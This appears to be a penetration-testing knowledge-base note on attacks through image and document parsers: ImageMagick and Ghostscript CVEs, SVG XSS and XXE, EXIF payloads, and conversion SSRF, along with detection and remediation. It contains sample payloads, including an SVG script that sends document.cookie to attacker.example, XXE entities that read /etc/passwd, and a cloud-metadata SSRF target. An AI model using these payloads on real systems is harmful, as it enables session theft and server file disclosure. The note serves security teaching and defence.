# Image and Document Parser Attacks

The most dangerous thing an application does with an uploaded file is often not storing it but *parsing* it — resizing an image, converting a document, reading its metadata — because every such parser is a large, format-handling codebase reached directly by untrusted input, and a malicious file that passes all upload validation can still exploit the parser itself.

---

## Overview

Every other note in this module tries to defeat a *filter*. This one assumes the filter won. The file is a genuine, valid image or document — it passes extension allow-lists, MIME checks, magic-byte checks, and even re-encoding, because there is nothing to re-encode away: the attack is in the legitimately-structured content that the parser is *supposed* to process. The parser is the vulnerability.

This is a categorically different and often higher-severity surface, for three reasons:

- **The parser runs server-side, unprompted.** A resize on upload, a thumbnail job, a PDF-to-image conversion, or an EXIF read happens automatically, so the attacker does not even need the file to be served back — merely uploading it triggers the vulnerable code.
- **Image and document libraries are enormous and delegate widely.** ImageMagick alone handles hundreds of formats and shells out to external programs (Ghostscript, delegates) for many of them. That breadth is attack surface: a single crafted file can reach code paths the application author never intended to expose.
- **Some formats are programs.** SVG is XML and can carry external entities and scripts. PostScript and PDF are Turing-complete document languages. "Parsing" one of these is closer to *executing* it, and the historical CVEs reflect that.

The four sub-surfaces this note develops:

| Surface | Mechanism | Outcome |
| --- | --- | --- |
| ImageMagick / GhostScript delegates | Crafted image triggers a delegate command or a coder bug | Server-side RCE, SSRF, file read |
| SVG | XML with external entities and inline script | [[XML-eXternal-entity(XXE)-Injection\|XXE]], [[Server-Side-Request-Forgery\|SSRF]], stored [[Cross-Site-Scripting(XSS)\|XSS]] |
| EXIF / metadata | Payload stored in a metadata field, executed by a later consumer | Stored XSS, second-order injection, tool RCE |
| Office / PDF conversion | Document-conversion pipeline parses attacker content | RCE, SSRF, file disclosure through the converter |

> [!warning] Authorized testing only
> Triggering a parser exploit can execute code on the target the instant the file is uploaded, with no second request needed, and can reach internal networks through delegate-driven SSRF. Test only against systems you own or are explicitly authorized in writing to test, use inert proof markers rather than live payloads for stored-XSS and SSRF checks, and never point an SSRF probe at infrastructure you are not scoped for.

---

## How It Works

### ImageMagick delegates and coders

ImageMagick processes a file in two risky ways. **Coders** are its internal per-format readers, some of which have had memory-safety and command-injection bugs. **Delegates** are *external* programs it invokes for formats it does not handle natively — and the historical disaster is that delegate command lines were built by string substitution with insufficient escaping.

**ImageTragick — CVE-2016-3714** (published 2016-05-05, CVSS 3.1 base 8.4 `CVSS:3.1/AV:L/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`, per NVD) is the canonical case: the EPHEMERAL, HTTPS, MVG, MSL, TEXT, SHOW, WIN, and PLT coders in ImageMagick before 6.9.3-10 (and 7.x before 7.0.1-1) let a remote attacker execute arbitrary code via shell metacharacters in a crafted image. A file whose content is an MVG/MSL directive with a shell metacharacter in a URL field reached the delegate command line and ran. The file could be *named* `.png` and even begin with image bytes, so upload filters were no defence — the payload was in the content the parser interpreted.

**CVE-2020-29599** (published 2020-12-07, CVSS 3.1 base 7.8 `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H`, per NVD) is the same shape more recently: ImageMagick before 6.9.11-40 / 7.x before 7.0.10-40 mishandled the `-authenticate` option for password-protected PDFs, and the user-controlled password was not sanitised, allowing shell-command injection via `coders/pdf.c`.

**CVE-2022-44268** (published 2023-02-06, CVSS 3.1 base 6.5 `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N`, per NVD) is a subtler information-disclosure bug: when ImageMagick 7.1.0-49 parses a crafted PNG (e.g. for a resize), the output image can embed the contents of an arbitrary file the `magick` process can read. The attacker uploads a PNG, the server resizes it, and the *resulting* image — served back as the user's avatar — contains bytes from a server-side file. This is arbitrary file read achieved entirely through the resize pipeline.

The defence ImageMagick itself ships is a **policy file**, and on this host the packaged default is already hardened — worth showing because it is the concrete control:

```xml
<!-- /etc/ImageMagick-7/policy.xml on this host — delegates and risky coders denied -->
<policy domain="delegate" rights="none" pattern="*" />
<policy domain="coder"    rights="none" pattern="*" />
<policy domain="coder"    rights="read|write" pattern="{GIF,JPEG,PNG,WEBP}" />
<policy domain="delegate" rights="none" pattern="URL" />
<policy domain="delegate" rights="none" pattern="HTTPS" />
<policy domain="delegate" rights="none" pattern="HTTP" />
```

Verified behaviour of that policy here: asking `magick` to convert an SVG carrying an external entity does not resolve the entity — with delegates denied, ImageMagick falls back to its internal MVG reader and errors out (`must specify image size … ReadMVGImage`) rather than fetching anything. An application that ships the *unrestricted* legacy policy, by contrast, exposes every one of the CVEs above.

### GhostScript

ImageMagick hands PostScript, EPS, and PDF to **Ghostscript**, so a Ghostscript RCE is reachable through an image upload that is really a document. Ghostscript is an interpreter for a full document language, and "sandbox escape" bugs recur:

- **CVE-2018-16509** (published 2018-09-05, CVSS 3.0 base 7.8 `CVSS:3.0/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H`, per NVD): Ghostscript before 9.24 mishandled `/invalidaccess` exceptions during restoration of privilege, letting crafted PostScript execute code via the `pipe` instruction.
- **CVE-2023-36664** (published 2023-06-25, CVSS 3.1 base 7.8 `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H`, per NVD): Ghostscript through 10.01.2 mishandled permission validation for pipe devices (the `%pipe%` prefix or a leading `|`), again reaching command execution.

The chain is: upload a `.jpg` that is actually a PostScript/EPS document → the application calls ImageMagick to make a thumbnail → ImageMagick delegates to Ghostscript → the crafted PostScript executes. The upload filter saw an image extension; the parser saw a program.

### SVG: an image that is also XML and script

SVG is not a raster format — it is an XML document the browser (and some server parsers) *execute*. That makes it three attacks at once, and it is why the module repeatedly warns to test SVG separately from other images: image allow-lists frequently include it precisely because it is an "image".

Verified here, `file` and PHP both classify an SVG as `image/svg+xml`, so an allow-list keyed on "is it an image" passes it straight through.

**Stored XSS** — an SVG served inline from the application origin runs its script in the victim's session:

```xml
<?xml version="1.0"?>
<!-- VULNERABLE payload: executes when the SVG is rendered inline from the app origin -->
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">
  <script>fetch('https://attacker.example/?c=' + document.cookie)</script>
</svg>
```

Whether this fires depends on how the SVG is served: inline (`Content-Type: image/svg+xml`, rendered in the page's origin) executes; served as `Content-Disposition: attachment` or from a separate origin with `nosniff` does not. That serving decision is the control.

**XXE / SSRF** — a *server-side* SVG parser (a rasteriser, a sanitiser that parses before cleaning, a thumbnailer) that resolves external entities turns the upload into [[XML-eXternal-entity(XXE)-Injection]]:

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>
```

If the parser resolves `&xxe;` and the rendered/echoed output includes the text node, `/etc/passwd` is disclosed. Pointing the entity at an internal URL (`http://169.254.169.254/…`) makes it [[SSRF-to-Cloud-Metadata|SSRF into cloud metadata]] instead. This is the same primitive as any XXE — see that note for blind and out-of-band exfiltration variants — reached through an image upload.

### EXIF and metadata payloads

Metadata fields hold arbitrary strings, and those strings are frequently *echoed* by a later consumer without encoding — a second-order injection where the upload is the storage step and the payload fires elsewhere.

Verified here: `exiftool -Comment='<?php echo "EXIF-OK"; ?>' real.jpg` writes the payload into the JPEG comment, and the string is present in the file while `getimagesize`/`identify` still report a clean, valid JPEG. A gallery that reads EXIF and prints the "Comment" or "Artist" field into an HTML page without encoding turns that into stored [[Cross-Site-Scripting(XSS)|XSS]]; a pipeline that passes a metadata value into a shell command turns it into command injection.

The metadata parser itself is also attack surface. **CVE-2021-22204** (published 2021-04-23, CVSS 3.1 base 6.8 `CVSS:3.1/AV:L/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L`, per NVD; NVD notes vector `AV:N` from a secondary source) is arbitrary code execution in ExifTool 7.44 and up via improper neutralisation of user data in the DjVu format — so merely *reading metadata* from a crafted upload with a vulnerable ExifTool executes code. Any service that runs `exiftool` on uploads must treat its version as security-relevant.

Verified here as the fix: re-encoding with `magick … -strip` removes the comment entirely — the re-encoded file no longer contains the `EXIF-OK` marker while the original did.

### Office and PDF conversion pipelines

Document-conversion services (LibreOffice headless, `unoconv`, `pdf2htmlEX`, wkhtmltopdf, ImageMagick+Ghostscript for PDF thumbnails) parse complex, scriptable formats:

- **wkhtmltopdf / headless-Chrome renderers** fetch resources named in the HTML/document, so a document with `<img src="http://169.254.169.254/…">` or a `file://` reference is an SSRF/file-read primitive against the converter's host.
- **LibreOffice** macros and external-data links can be triggered by conversion in some configurations.
- **PDF** carries JavaScript, `/OpenAction`, and external references; a converter that honours them, or a Ghostscript backend, inherits the CVEs above.

The common shape is: the converter is a browser or an interpreter, and "convert this document" means "parse and partially execute attacker content on the server". The webp decoder path is worth flagging too — **CVE-2023-4863** (published 2023-09-12, CVSS 3.1 base 8.8 `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H`, per NVD) is a heap buffer overflow in libwebp before 1.3.2, reachable anywhere a crafted WebP is decoded, which includes server-side image pipelines that accept WebP.

---

## Finding It

1. **Determine whether the server parses at all, and with what.** Upload a benign image and watch for resizing (dimensions changed, metadata stripped, format converted) — that reveals a server-side parser. Error messages, `Server-Timing`, and subtle output differences often name the library. White-box, [[Dependency-and-SCA-Review]] and [[Git-History-Secret-Mining|source access]] tell you the exact library and version, which maps directly to the CVE list above.
2. **Version-map before payload-crafting.** These are version-specific bugs. A parser attack is only worth attempting if the installed version is in range — establish the version (or its absence) first, and *omit any CVE you cannot tie to a confirmed version*.
3. **Test SVG in isolation.** Upload an SVG with a benign external entity pointing at a collaborator/OAST endpoint ([[Blind-SSRF]] technique) and watch for the callback — that proves server-side entity resolution without disclosing anything. Separately, check whether an uploaded SVG is served inline (`Content-Type: image/svg+xml`, no `nosniff`, same origin) to assess stored XSS.
4. **Test metadata echo.** Upload an image whose EXIF `Comment`/`Artist` contains an inert marker and look for it reflected, unencoded, anywhere the application displays image details — that is the stored-XSS/second-order path.
5. **Probe the document pipeline for SSRF.** If PDFs or Office files are converted, embed an external reference to an OAST endpoint and watch for the server-side fetch — the converter reaching out confirms the primitive.
6. **Assume no second request is needed.** Unlike a webshell, a parser exploit often fires on upload. Treat the upload itself as the trigger and monitor OAST/callbacks immediately.

Do not fabricate CVE applicability. If you cannot confirm the version, report the *class* ("the upload is resized by ImageMagick; if the version predates the ImageTragick fixes it is exploitable") rather than asserting a specific CVE against an unknown build.

---

## Exploitation

An SVG-to-XXE file-read against a server-side rasteriser that resolves entities, using an inert target for the proof:

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="30">
  <text x="0" y="20">&xxe;</text>
</svg>
```

Upload as `avatar.svg`; if the thumbnailer resolves the entity, the rendered PNG (or an echoed error) contains the host's name — a low-impact, high-signal proof that escalates to `/etc/passwd` or internal URLs only with explicit authorization. For blind parsers, swap the local `file://` for an external DTD and use the out-of-band exfiltration pattern from [[XML-eXternal-entity(XXE)-Injection]].

The ImageMagick delegate route, when the target ships the unrestricted legacy policy and a vulnerable version, is a document disguised as an image whose content carries the coder directive; because it depends entirely on the specific version and policy, verify both before attempting it, and prefer a non-destructive proof (a DNS callback via a denied-by-default delegate) over a command that changes state.

For the metadata path, the "exploit" is second-order: upload the EXIF-laden image, then browse to wherever the application displays image details and confirm the marker rendered as active script rather than encoded text.

---

## Impact

| Aspect | Detail |
| --- | --- |
| Server-side RCE | ImageMagick/Ghostscript delegate and coder bugs execute on upload, no second request needed |
| Arbitrary file read | CVE-2022-44268-style PNG file-embedding, or SVG/XXE `file://` disclosure |
| SSRF | SVG external entities and document-converter fetches reach internal services and cloud metadata |
| Stored XSS | Inline-served SVG, or echoed unencoded EXIF metadata, executes in victims' sessions |
| Denial of service | Malformed images and decompression-heavy formats exhaust parser memory/CPU |
| Second-order injection | Metadata values consumed downstream by a shell, template, or query become injection there |
| Lateral movement | The parser typically runs on an internal worker; exploiting it reaches beyond the web tier |

---

## Detection

- **Parser crashes and resource spikes.** Segfaults, OOM kills, and CPU spikes in the image/document worker correlated with an upload are the operational signature of a parser being attacked; monitor and alert on converter process health.
- **Delegate and pipe invocations.** ImageMagick/Ghostscript spawning `curl`, `wget`, a shell, or a `%pipe%` device is never legitimate for a resize — alert on the image worker forking unexpected child processes.
- **Outbound connections from the parser host.** A resize or conversion that produces an outbound HTTP/DNS request is SSRF or a delegate fetch; egress monitoring on the worker is the clearest signal, and OAST callbacks during testing prove it directly.
- **Metadata containing markup or code.** Scan uploaded files' EXIF/XMP/comment fields for `<script`, `<?php`, and shell metacharacters before storing — legitimate metadata does not contain them.
- **SVG served inline.** Log and review any path serving user content with `Content-Type: image/svg+xml` from the application origin without `nosniff`; that combination is the stored-XSS enabler.
- **Version drift in parsers.** Track the installed versions of ImageMagick, Ghostscript, ExifTool, libwebp, and the conversion stack against the CVE list; an out-of-date parser on an upload path is a finding before any payload is sent.

---

## Remediation

1. **Restrict the parser's policy.** Ship a hardened ImageMagick `policy.xml` that denies delegates and all coders except the raster formats you need — the packaged default on this host already does exactly this (`delegate rights="none"`, `coder rights="none"` except `{GIF,JPEG,PNG,WEBP}`), and it demonstrably prevents SVG entity resolution. Do not replace it with the permissive legacy policy.
2. **Do not let image tools touch documents.** Disable the PS/EPS/PDF coders (and thus the Ghostscript delegate) unless you genuinely need them; most avatar/thumbnail pipelines never should.
3. **Re-encode and strip.** Decode and re-encode every raster upload, and `-strip`/`stripImage()` to remove metadata — verified here to remove an EXIF-embedded payload. This closes the metadata route and most coder tricks in one step, at the cost of nothing for legitimate images.
4. **Sanitise or rasterise SVG server-side.** Never serve uploaded SVG inline from the application origin. Either convert it to a raster format with a delegate-restricted, entity-disabled parser, or run it through a dedicated SVG sanitiser (allow-listing elements/attributes) — and always add `Content-Security-Policy`, `X-Content-Type-Options: nosniff`, and `Content-Disposition: attachment` for any SVG that is stored. Disable external entity resolution (`XXE`-safe parser configuration) for every XML parser in the path — see [[XML-eXternal-entity(XXE)-Injection]] for the per-parser flags.
5. **Encode metadata on output.** Treat every metadata field as untrusted user input at the point it is displayed or passed downstream; contextually encode it, never interpolate it into HTML, a shell, or a query.
6. **Sandbox and isolate the parser.** Run image/document conversion as an unprivileged user in a container with no network egress and a read-only filesystem outside a scratch directory, so a parser RCE or SSRF lands somewhere inert. Restrict the converter's outbound network to nothing by default.
7. **Patch relentlessly and pin versions.** Keep ImageMagick, Ghostscript, ExifTool, libwebp, and the conversion stack current, and treat their versions as security-critical dependencies tracked by [[Dependency-and-SCA-Review]]. Every CVE cited here is fixed in a specific version — being past it is the fix.
8. **Prefer minimal, memory-safe decoders where possible.** A narrow single-format library exposed to untrusted input is a smaller target than a universal converter that delegates to interpreters.

---

## References

- [ImageMagick — Security Policy (policy.xml)](https://imagemagick.org/script/security-policy.php)
- [NVD — CVE-2016-3714 (ImageTragick)](https://nvd.nist.gov/vuln/detail/CVE-2016-3714)
- [NVD — CVE-2020-29599 (ImageMagick PDF -authenticate command injection)](https://nvd.nist.gov/vuln/detail/CVE-2020-29599)
- [NVD — CVE-2022-44268 (ImageMagick PNG file disclosure)](https://nvd.nist.gov/vuln/detail/CVE-2022-44268)
- [NVD — CVE-2018-16509 (Ghostscript -dSAFER bypass)](https://nvd.nist.gov/vuln/detail/CVE-2018-16509)
- [NVD — CVE-2023-36664 (Ghostscript pipe device)](https://nvd.nist.gov/vuln/detail/CVE-2023-36664)
- [NVD — CVE-2021-22204 (ExifTool DjVu RCE)](https://nvd.nist.gov/vuln/detail/CVE-2021-22204)
- [NVD — CVE-2023-4863 (libwebp heap overflow)](https://nvd.nist.gov/vuln/detail/CVE-2023-4863)
- [OWASP Cheat Sheet Series — XML External Entity Prevention](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
- [W3C — Scalable Vector Graphics (SVG) 1.1](https://www.w3.org/TR/SVG11/)

---

## Related

- [[Polyglot-Files]] — the file that passes validation and reaches the parser is frequently a polyglot; this note is what the parser then does with it.
- [[Upload-Filter-Bypass]] — the layers this surface sits beyond; here validation succeeded and the content itself is the attack.
- [[XML-eXternal-entity(XXE)-Injection]] — the full XXE technique that an SVG or XML upload becomes when a server-side parser resolves entities.
- [[Server-Side-Request-Forgery]] — reached through SVG entities and document-converter fetches.
- [[SSRF-to-Cloud-Metadata]] — where a parser SSRF is pointed to harvest instance credentials.
- [[Cross-Site-Scripting(XSS)]] — the stored-XSS outcome of inline SVG and echoed metadata.
- [[Dependency-and-SCA-Review]] — how to find the vulnerable parser versions that make these CVEs applicable.
- [[Archive-Extraction-Attacks]] — the sibling "processing is the attack surface" case for archives rather than parsers.
- [[File-Upload-Vulnerabilities]] — the module hub; this is the image/document-parser row of its attack-surface table.
